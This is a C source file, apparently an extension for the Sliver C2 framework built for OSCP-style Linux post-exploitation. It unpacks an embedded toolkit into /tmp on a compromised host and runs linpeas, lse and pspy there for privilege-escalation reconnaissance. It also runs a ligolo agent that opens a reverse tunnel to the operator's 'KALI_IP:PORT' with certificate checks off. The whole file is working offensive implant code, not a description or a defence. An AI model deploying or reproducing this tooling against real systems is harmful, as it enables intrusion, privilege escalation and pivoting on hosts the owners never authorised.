#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>
#include <wordexp.h>

typedef int (*sliver_output)(char *, int);
extern const unsigned char toolkit_start[], toolkit_end[];
static const char *stage_dir = "/tmp/oscp-linux-tools-1.0.1";

#define OUTPUT_CMD "oscp-linux-output"
#define STATUS_CMD "oscp-linux-status"
#define DEFAULT_TOOL "oscp-linpeas"

/* After launching a tool, wait up to this long for it to finish before
 * falling back to the background model (see windows.c for rationale).
 * Overridable at compile time (e.g. tests build with a short wait). */
#ifndef AUTO_WAIT_MS
#define AUTO_WAIT_MS 10000
#endif

struct tool { const char *name; const char *file; int shell; int ligolo; };
static const struct tool tools[] = {
    {"oscp-linpeas", "linpeas.sh", 1, 0},
    {"oscp-lse", "lse.sh", 1, 0},
    {"oscp-pspy", "pspy64", 0, 0},
    {"oscp-ligolo-agent", "ligolo-agent", 0, 1},
};

static int emit(sliver_output cb, const char *message) {
    if (cb && message) cb((char *)message, (int)strlen(message));
    return 0;
}

static int join(char *out, size_t cap, const char *leaf) {
    int n = snprintf(out, cap, "%s/%s", stage_dir, leaf);
    return n > 0 && (size_t)n < cap;
}

static int ensure_staged(sliver_output cb) {
    char sentinel[256];
    if (!join(sentinel, sizeof(sentinel), ".complete")) return emit(cb, "ERROR: stage path too long\n");
    if (access(sentinel, R_OK) == 0) return 1;
    if (mkdir(stage_dir, 0700) < 0 && errno != EEXIST) return emit(cb, "ERROR: cannot create tool directory\n");
    char archive[256];
    if (!join(archive, sizeof(archive), "toolkit.tar.gz")) return emit(cb, "ERROR: archive path too long\n");
    int file = open(archive, O_CREAT | O_TRUNC | O_WRONLY, 0600);
    if (file < 0) return emit(cb, "ERROR: cannot write embedded archive\n");
    const unsigned char *ptr = toolkit_start;
    size_t remaining = (size_t)(toolkit_end - toolkit_start);
    while (remaining) {
        ssize_t n = write(file, ptr, remaining);
        if (n <= 0) { close(file); return emit(cb, "ERROR: incomplete archive write\n"); }
        ptr += n; remaining -= (size_t)n;
    }
    close(file);
    pid_t pid = fork();
    if (pid < 0) return emit(cb, "ERROR: cannot start extraction\n");
    if (pid == 0) {
        execl("/bin/tar", "tar", "-xzf", archive, "-C", stage_dir, (char *)NULL);
        _exit(127);
    }
    int status = 0;
    char check[256];
    if (!join(check, sizeof(check), "linpeas.sh") ||
        waitpid(pid, &status, 0) < 0 || !WIFEXITED(status) || WEXITSTATUS(status) != 0 || access(check, R_OK) != 0)
        return emit(cb, "ERROR: archive extraction failed\n");
    char binary[256];
    if (join(binary, sizeof(binary), "pspy64")) chmod(binary, 0700);
    if (join(binary, sizeof(binary), "ligolo-agent")) chmod(binary, 0700);
    file = open(sentinel, O_CREAT | O_TRUNC | O_WRONLY, 0600);
    if (file < 0) return emit(cb, "ERROR: cannot mark extraction complete\n");
    close(file);
    return 1;
}

static int process_info(pid_t pid, unsigned long long *start, char *state) {
    char path[64], line[1024];
    snprintf(path, sizeof(path), "/proc/%ld/stat", (long)pid);
    FILE *file = fopen(path, "r");
    if (!file) return 0;
    int ok = fgets(line, sizeof(line), file) != NULL;
    fclose(file);
    if (!ok) return 0;
    char *rest = strrchr(line, ')');
    if (!rest || rest[1] != ' ') return 0;
    char *save = NULL;
    for (int field = 3; field <= 22; field++) {
        char *value = strtok_r(field == 3 ? rest + 2 : NULL, " ", &save);
        if (!value) return 0;
        if (field == 3) *state = value[0];
        if (field == 22) *start = strtoull(value, NULL, 10);
    }
    return 1;
}

static void human_size(unsigned long long bytes, char *out, size_t cap) {
    if (bytes >= 1048576ULL) snprintf(out, cap, "%.1f MB", (double)bytes / 1048576.0);
    else if (bytes >= 1024ULL) snprintf(out, cap, "%.1f KB", (double)bytes / 1024.0);
    else snprintf(out, cap, "%llu B", bytes);
}

/* Remember the most recently launched tool so oscp-linux-output with no
 * argument can default to it. */
static void write_last(const char *name) {
    char path[256];
    if (!join(path, sizeof(path), ".last")) return;
    int f = open(path, O_CREAT | O_TRUNC | O_WRONLY, 0600);
    if (f < 0) return;
    ssize_t w = write(f, name, strlen(name));
    (void)w;
    close(f);
}

static int read_last(char *out, size_t cap) {
    char path[256];
    if (!join(path, sizeof(path), ".last")) return 0;
    int f = open(path, O_RDONLY);
    if (f < 0) return 0;
    ssize_t n = read(f, out, cap - 1);
    close(f);
    if (n <= 0) return 0;
    out[n] = 0;
    size_t len = strlen(out);
    while (len && (out[len-1] == ' ' || out[len-1] == '\r' || out[len-1] == '\n')) out[--len] = 0;
    return len > 0;
}

/* Determine a tool's current state plus its pid and captured-byte count. */
static const char *probe_status(size_t index, long *pid_out, unsigned long long *bytes_out) {
    long pid = 0;
    unsigned long long bytes = 0;
    const char *status = "NOT_STARTED";
    char log_name[100], state_name[100], log_path[256], state_path[256];
    snprintf(log_name, sizeof(log_name), "%s.log", tools[index].name);
    snprintf(state_name, sizeof(state_name), "%s.state", tools[index].name);
    if (join(log_path, sizeof(log_path), log_name) && join(state_path, sizeof(state_path), state_name)) {
        struct stat attrs;
        if (stat(log_path, &attrs) == 0) { bytes = (unsigned long long)attrs.st_size; status = "UNTRACKED"; }
        FILE *record = fopen(state_path, "r");
        if (record) {
            unsigned long long saved = 0;
            int valid = fscanf(record, "%ld %llu", &pid, &saved) == 2;
            fclose(record);
            if (valid && pid > 0) {
                unsigned long long current = 0; char state = 0;
                if (process_info((pid_t)pid, &current, &state) && saved && current == saved)
                    status = (state == 'Z' || state == 'X') ? "FINISHED" : "RUNNING";
                else status = "FINISHED";
            } else status = "UNKNOWN";
        }
    }
    if (pid_out) *pid_out = pid;
    if (bytes_out) *bytes_out = bytes;
    return status;
}

/* Emit a tool's captured log (last 256 KiB), preceded by an optional header. */
static int emit_log(size_t index, const char *header, sliver_output cb) {
    char log_path[256], log_name[128];
    snprintf(log_name, sizeof(log_name), "%s.log", tools[index].name);
    if (!join(log_path, sizeof(log_path), log_name)) return emit(cb, "ERROR: log path too long\n");
    if (header) emit(cb, header);
    int file = open(log_path, O_RDONLY);
    if (file < 0) return emit(cb, "[no output file yet]\n");
    off_t length = lseek(file, 0, SEEK_END);
    if (length < 0) { close(file); return emit(cb, "ERROR: cannot read output size\n"); }
    const char *notice = "[showing last 256 KiB]\n";
    size_t prefix = 0;
    if (length > 262144) {
        if (lseek(file, -262144, SEEK_END) < 0) { close(file); return emit(cb, "ERROR: cannot seek output\n"); }
        prefix = strlen(notice);
    } else lseek(file, 0, SEEK_SET);
    char *buffer = (char *)malloc(262144 + prefix);
    if (!buffer) { close(file); return emit(cb, "ERROR: out of memory\n"); }
    if (prefix) memcpy(buffer, notice, prefix);
    ssize_t n = read(file, buffer + prefix, 262144);
    close(file);
    if (n > 0 && cb) cb(buffer, (int)(prefix + n));
    if (n == 0) emit(cb, "[no output captured yet]\n");
    if (n < 0) emit(cb, "ERROR: reading output failed\n");
    free(buffer);
    return 0;
}

static int run_tool(size_t index, char *args, uint32_t size, sliver_output cb) {
    if (index >= sizeof(tools)/sizeof(tools[0])) return emit(cb, "ERROR: unknown tool\n");
    if (size > 4096) return emit(cb, "ERROR: arguments too long\n");
    char input[4097] = {0};
    if (args && size) memcpy(input, args, size);
    if (!ensure_staged(cb)) return 0;
    char binary[256], log_path[256], log_name[100];
    if (!join(binary, sizeof(binary), tools[index].file)) return emit(cb, "ERROR: tool path too long\n");
    snprintf(log_name, sizeof(log_name), "%s.log", tools[index].name);
    if (!join(log_path, sizeof(log_path), log_name)) return emit(cb, "ERROR: log path too long\n");

    wordexp_t parsed = {0};
    if (!tools[index].ligolo && size && wordexp(input, &parsed, WRDE_NOCMD) != 0)
        return emit(cb, "ERROR: invalid tool arguments\n");
    if (tools[index].ligolo && (!size || strchr(input, ' ') || !strchr(input, ':')))
        return emit(cb, "ERROR: supply KALI_IP:PORT\n");
    pid_t pid = fork();
    if (pid < 0) { wordfree(&parsed); return emit(cb, "ERROR: cannot start tool\n"); }
    if (pid == 0) {
        setsid();
        int log = open(log_path, O_CREAT | O_TRUNC | O_WRONLY, 0600);
        int in = open("/dev/null", O_RDONLY);
        if (log < 0 || in < 0) _exit(126);
        dup2(log, STDOUT_FILENO); dup2(log, STDERR_FILENO); dup2(in, STDIN_FILENO);
        close(log); close(in);
        if (tools[index].ligolo) {
            execl(binary, binary, "-connect", input, "-ignore-cert", "-retry", (char *)NULL);
        } else {
            size_t extra = parsed.we_wordc;
            char **argv = (char **)calloc(extra + 4, sizeof(char *));
            if (!argv) _exit(125);
            size_t at = 0;
            if (tools[index].shell) argv[at++] = "/bin/sh";
            argv[at++] = binary;
            for (size_t i = 0; i < extra; i++) argv[at++] = parsed.we_wordv[i];
            argv[at] = NULL;
            execv(argv[0], argv);
        }
        _exit(127);
    }
    wordfree(&parsed);
    char state_name[100], state_path[256];
    snprintf(state_name, sizeof(state_name), "%s.state", tools[index].name);
    if (join(state_path, sizeof(state_path), state_name)) {
        unsigned long long start = 0; char state = 0;
        process_info(pid, &start, &state);
        FILE *record = fopen(state_path, "w");
        if (record) { fprintf(record, "%ld %llu\n", (long)pid, start); fclose(record); }
    }
    write_last(tools[index].name);
    int finished = 0, code = -1;
    for (int elapsed = 0; elapsed < AUTO_WAIT_MS; elapsed += 200) {
        int wstatus = 0;
        pid_t r = waitpid(pid, &wstatus, WNOHANG);
        if (r == pid) { finished = 1; if (WIFEXITED(wstatus)) code = WEXITSTATUS(wstatus); break; }
        if (r < 0) break;
        struct timespec ts = {0, 200L * 1000 * 1000};
        nanosleep(&ts, NULL);
    }
    if (finished) {
        char header[200];
        if (code >= 0) snprintf(header, sizeof(header), "=== %s - finished (exit %d) ===\n", tools[index].name, code);
        else snprintf(header, sizeof(header), "=== %s - finished ===\n", tools[index].name);
        return emit_log(index, header, cb);
    }
    char message[400];
    snprintf(message, sizeof(message),
        "%s is still running (pid=%ld).\n"
        "  Show output when ready:  " OUTPUT_CMD "\n"
        "  Check progress:          " STATUS_CMD "\n",
        tools[index].name, (long)pid);
    return emit(cb, message);
}

static void status_one(size_t index, char *message, size_t cap) {
    long pid = 0;
    unsigned long long bytes = 0;
    const char *status = probe_status(index, &pid, &bytes);
    char size_text[32];
    human_size(bytes, size_text, sizeof(size_text));
    if (pid)
        snprintf(message, cap, "  %-20s %-11s pid=%-6ld %s\n", tools[index].name, status, pid, size_text);
    else
        snprintf(message, cap, "  %-20s %-11s\n", tools[index].name, status);
}

static int status_tool(char *args, uint32_t size, sliver_output cb) {
    if (size > 100) return emit(cb, "ERROR: tool name too long\n");
    if (args && size) {
        char name[101] = {0}; memcpy(name, args, size);
        size_t len = strlen(name);
        while (len && (name[len-1] == ' ' || name[len-1] == '\r' || name[len-1] == '\n')) name[--len] = 0;
        for (size_t i = 0; i < sizeof(tools)/sizeof(tools[0]); i++)
            if (strcmp(name, tools[i].name) == 0) {
                char message[500]; status_one(i, message, sizeof(message));
                return emit(cb, message);
            }
        return emit(cb, "ERROR: unknown tool name\n");
    }
    char listing[4096] = {0};
    const char *head = "  Tool                 Status      Details\n";
    size_t used = strlen(head);
    memcpy(listing, head, used);
    for (size_t i = 0; i < sizeof(tools)/sizeof(tools[0]); i++) {
        char line[500]; status_one(i, line, sizeof(line));
        size_t length = strlen(line);
        if (used + length >= sizeof(listing)) break;
        memcpy(listing + used, line, length);
        used += length;
    }
    return emit(cb, listing);
}

static int output_tool(char *args, uint32_t size, sliver_output cb) {
    if (size > 100) return emit(cb, "ERROR: tool name too long\n");
    char name[101] = {0};
    if (args && size) {
        memcpy(name, args, size);
        size_t len = strlen(name);
        while (len && (name[len - 1] == ' ' || name[len - 1] == '\r' || name[len - 1] == '\n')) name[--len] = 0;
    }
    if (!name[0] && !read_last(name, sizeof(name)))
        return emit(cb, "ERROR: no tool has been run yet; name one, e.g. " OUTPUT_CMD " " DEFAULT_TOOL "\n");
    size_t i;
    for (i = 0; i < sizeof(tools)/sizeof(tools[0]); i++) if (strcmp(name, tools[i].name) == 0) break;
    if (i == sizeof(tools)/sizeof(tools[0])) return emit(cb, "ERROR: unknown tool name\n");
    long pid = 0;
    unsigned long long bytes = 0;
    const char *status = probe_status(i, &pid, &bytes);
    char size_text[32];
    human_size(bytes, size_text, sizeof(size_text));
    char header[200];
    if (pid)
        snprintf(header, sizeof(header), "=== %s - %s (pid=%ld, %s) ===\n", tools[i].name, status, pid, size_text);
    else
        snprintf(header, sizeof(header), "=== %s - %s (%s) ===\n", tools[i].name, status, size_text);
    return emit_log(i, header, cb);
}

#define EXPORT_TOOL(symbol, index) __attribute__((visibility("default"))) int symbol(char *a, uint32_t s, sliver_output c) { return run_tool(index,a,s,c); }
EXPORT_TOOL(OsCpLinPEAS, 0)
EXPORT_TOOL(OsCpLSE, 1)
EXPORT_TOOL(OsCpPspy, 2)
EXPORT_TOOL(OsCpLinuxLigolo, 3)
__attribute__((visibility("default"))) int OsCpLinuxOutput(char *a, uint32_t s, sliver_output c) { return output_tool(a,s,c); }
__attribute__((visibility("default"))) int OsCpLinuxStatus(char *a, uint32_t s, sliver_output c) { return status_tool(a,s,c); }
